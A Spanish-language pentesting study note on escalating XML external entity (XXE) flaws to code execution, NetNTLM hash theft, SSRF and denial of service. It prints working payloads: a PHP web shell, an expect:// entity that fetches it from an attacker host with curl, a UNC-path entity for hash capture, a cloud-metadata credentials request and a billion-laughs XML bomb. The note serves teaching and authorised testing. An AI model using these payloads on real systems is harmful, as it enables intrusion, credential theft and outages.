---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XXE
Descripción: "La jerarquía de impacto real: lectura y SSRF primero, robo de hash NetNTLM en Windows, y por qué el RCE directo y el DoS son reliquias"
Fecha de actualización: 2026-12-11
Nota previa: "[[15 - Divulgación de archivos locales]]"
Nota siguiente: "[[17 - Divulgación avanzada de archivos]]"
Area: "[[XXE.base|XXE]]"
---

Más allá de leer ficheros, un XXE puede escalar a `RCE`, pivotar a la red interna con `SSRF` o tumbar el servidor con `DoS`. La viabilidad de cada uno varía mucho según el stack — aquí, qué funciona hoy y qué es reliquia.

# XXE a RCE

Conseguir ejecución directa por XXE es **difícil** y depende del entorno. Vías, de más a menos fiable:

1. <mark style="background: #FFB86CA6;">Leer una clave `id_rsa`</mark> y entrar por SSH — la vía más habitual en la práctica (es un [[15 - Divulgación de archivos locales|file read]] con buen objetivo).
2. **Robo de hash NetNTLM en Windows** (ver abajo).
3. El wrapper PHP `expect://`, que ejecuta comandos — pero requiere el módulo `expect` instalado y **habilitado**, algo **raro** en PHP moderno.

Si la app refleja la salida y `expect` está activo, un comando simple:

```xml
<!ENTITY company SYSTEM "expect://id">
```

Para algo más complejo (traer una web shell), el XML se rompe con espacios y ciertos caracteres, así que sustituimos espacios por `$IFS` y evitamos `|`, `>`, `{`:

```shell-session
$ echo '<?php system($_REQUEST["cmd"]);?>' > shell.php
$ sudo python3 -m http.server 80
```

```xml
<?xml version="1.0"?>
<!DOCTYPE email [
  <!ENTITY company SYSTEM "expect://curl$IFS-O$IFS'OUR_IP/shell.php'">
]>
<root><email>&company;</email></root>
```

Tras el request recibimos la petición de `shell.php` y luego interactuamos con la web shell.

> [!warning]+ Realidad en 2026
> `expect` **no** viene habilitado por defecto en PHP moderno, así que este RCE directo casi nunca funciona. Por eso <mark style="background: #FFB8EBA6;">el XXE se usa sobre todo para leer ficheros y código fuente</mark>, que luego revelan otras vías de RCE (credenciales, claves, deserialización, [[00 - Introducción a Command Injection|command injection]]).

## La vía moderna: `php://filter` + CVE-2024-2961

Antes de dar por imposible el RCE conviene descartar esta, porque <mark style="background: #FF5582A6;">es hoy la ruta más realista de lectura de ficheros a ejecución de código en PHP</mark>, y no necesita `expect` ni ningún módulo exótico.

`CVE-2024-2961` es una escritura fuera de límites en `iconv()` de **glibc ≤ 2.39** al convertir a `ISO-2022-CN-EXT`. Como los filtros de `php://filter` llaman a `iconv()`, una cadena de conversiones elegida corrompe el heap de PHP de forma controlada hasta lograr ejecución (Charles Fol, Ambionics/LEXFO, mayo de 2024). El detalle y los límites prácticos están en [[15 - Divulgación de archivos locales|la nota 15]].

Lo que hay que comprobar para saber si aplica:

| Comprobación | Cómo |
| - | - |
| ¿Es PHP? | Cabeceras, extensiones, `X-Powered-By`, el comportamiento de `php://filter` |
| ¿Qué glibc? | Leer `/proc/version` o el fichero de versión de la distribución con el propio XXE |
| ¿Cabe el payload? | <mark style="background: #FFB8EBA6;">La cadena de filtros es enorme</mark>: a través de un atributo de entidad XML es el límite real |

## Robo de hashes NetNTLM (Windows)

En back-ends Windows, apuntar una entidad a una **ruta UNC** en nuestro servidor fuerza al servidor a autenticarse contra nosotros, filtrando su hash `NetNTLMv2`, que capturamos con `Responder` o `impacket-smbserver` y crackeamos/relayeamos:

```xml
<!ENTITY company SYSTEM "\\OUR_IP\share\x">
```

Es una técnica muy viva en pentest interno moderno; convierte un XXE en un pie de entrada al dominio.

# XXE a SSRF

<mark style="background: #8000E1A6;">La entidad externa puede apuntar a una URL en vez de a un fichero</mark>, convirtiendo el XXE en [[00 - Introducción a los ataques server-side|SSRF]]: enumerar puertos internos, acceder a paneles restringidos, o —crítico en cloud— <mark style="background: #FFB86CA6;">golpear el endpoint de metadatos</mark>:

```xml
<!DOCTYPE email [
  <!ENTITY company SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
```

> [!warning]+ Errata importante: el XXE no llega a los metadatos modernos
> El payload de arriba es el que aparece en todo el material clásico, y <mark style="background: #FF5582A6;">hoy falla en la mayoría de entornos</mark>. El motivo es estructural y conviene entenderlo: una entidad externa solo puede emitir una **petición `GET` sin cabeceras personalizadas**. No puedes elegir el método, ni añadir una cabecera, ni leer una redirección.
>
> | Servicio de metadatos | Qué exige | ¿Alcanzable por XXE? |
> | - | - | - |
> | AWS **IMDSv1** | Un `GET` a secas | <mark style="background: #FFB86CA6;">Sí</mark> |
> | AWS **IMDSv2** | `PUT` a `/latest/api/token` con cabecera de TTL, luego `GET` con la cabecera del token | **No**: hacen falta dos peticiones, un `PUT` y cabeceras |
> | GCP | Cabecera `Metadata-Flavor: Google` | No |
> | Azure IMDS | Cabecera `Metadata: true` | No |
>
> Así que antes de escribir "SSRF a credenciales de nube" en un informe, comprueba si el objetivo tiene IMDSv2 forzado —lo es por defecto en las instancias recientes— porque entonces el payload no hace nada. <mark style="background: #8000E1A6;">La capacidad útil de un SSRF por XXE no son los metadatos: es la red interna</mark>, donde un `GET` sin cabeceras basta para alcanzar paneles de administración, Elasticsearch, Redis sobre HTTP, bases de datos con interfaz web y servicios internos sin autenticación.

Las limitaciones generales del SSRF vía XXE, que conviene tener presentes para no perder tiempo:

| Limitación | Consecuencia |
| - | - |
| Solo `GET`, sin cabeceras | Fuera los servicios que exigen método o cabecera |
| No sigues redirecciones de forma controlada | Un `302` normalmente corta la cadena |
| La respuesta debe ser XML válido para reflejarse | <mark style="background: #FFB8EBA6;">Una respuesta HTML o JSON rompe el parseo</mark>: úsala como oráculo ciego o combínala con `CDATA` |
| El contenido pasa por el parser | Un `&` o un `<` en la respuesta del servicio interno aborta la entidad |

<mark style="background: #FF5582A6;">La tercera fila es la que más confunde</mark>: el SSRF *funciona* —el servidor hace la petición— pero no ves nada porque la respuesta no es XML. Ahí el oráculo es la diferencia entre "conexión rechazada" y "conexión aceptada": tiempos de respuesta y mensajes de error distintos convierten el XXE en un escáner de puertos interno aunque no leas una sola respuesta.

Las técnicas completas de SSRF (bypass de filtros, esquemas alternativos, metadatos AWS/GCP/Azure) están en el módulo de [[00 - Introducción a los ataques server-side|Server-Side Attacks]] y aplican igual vía XXE. Es, con diferencia, la escalada **más rentable hoy** cuando el RCE directo no está disponible.

# XXE a DoS (reliquia)

El clásico *billion laughs* (o *XML bomb*) define entidades que se auto-referencian exponencialmente hasta agotar la memoria:

```xml
<!DOCTYPE email [
  <!ENTITY a0 "DOS">
  <!ENTITY a1 "&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;&a0;">
  <!ENTITY a2 "&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;&a1;">
  <!-- ... hasta a10 -->
]>
```

Cada nivel multiplica ×10 el anterior. <mark style="background: #FF5582A6;">Ya **no** funciona en la mayoría de stacks modernos</mark> porque los **parsers XML actuales** (`libxml2`, Xerces con *secure processing*, MSXML) limitan por defecto la profundidad y la expansión de entidades. La protección vive en la **librería XML del backend**, no en el servidor web (Apache/nginx no parsean el cuerpo XML). Consérvalo como prueba de concepto histórica, no como ataque real.

> [!info]+ Jerarquía de impacto realista
> En un pentest 2026, prioriza así lo que un XXE te da: **(1)** lectura de ficheros/código fuente → **(2)** SSRF (metadatos cloud, red interna) → **(3)** robo de hash NetNTLM (Windows) → **(4)** RCE directo (`expect`, raro) → **(5)** DoS (obsoleto). Casi todo el valor está en los dos primeros.

Cuando el fichero rompe el XML o la app no refleja la entidad, pasamos a [[17 - Divulgación avanzada de archivos|técnicas avanzadas (CDATA, error-based)]].

> [!info]+ Fuentes de referencia
> - PortSwigger — [Exploiting XXE to perform SSRF](https://portswigger.net/web-security/xxe#exploiting-xxe-to-perform-ssrf-attacks)
> - HackTricks — [XXE to SSRF / RCE](https://book.hacktricks.xyz/pentesting-web/xxe-xee-xml-external-entity)
> - GTFOBins/UNC — robo de hash vía [Responder](https://github.com/lgandx/Responder)
> - HTB Academy — *Web Attacks* (base, 2021)
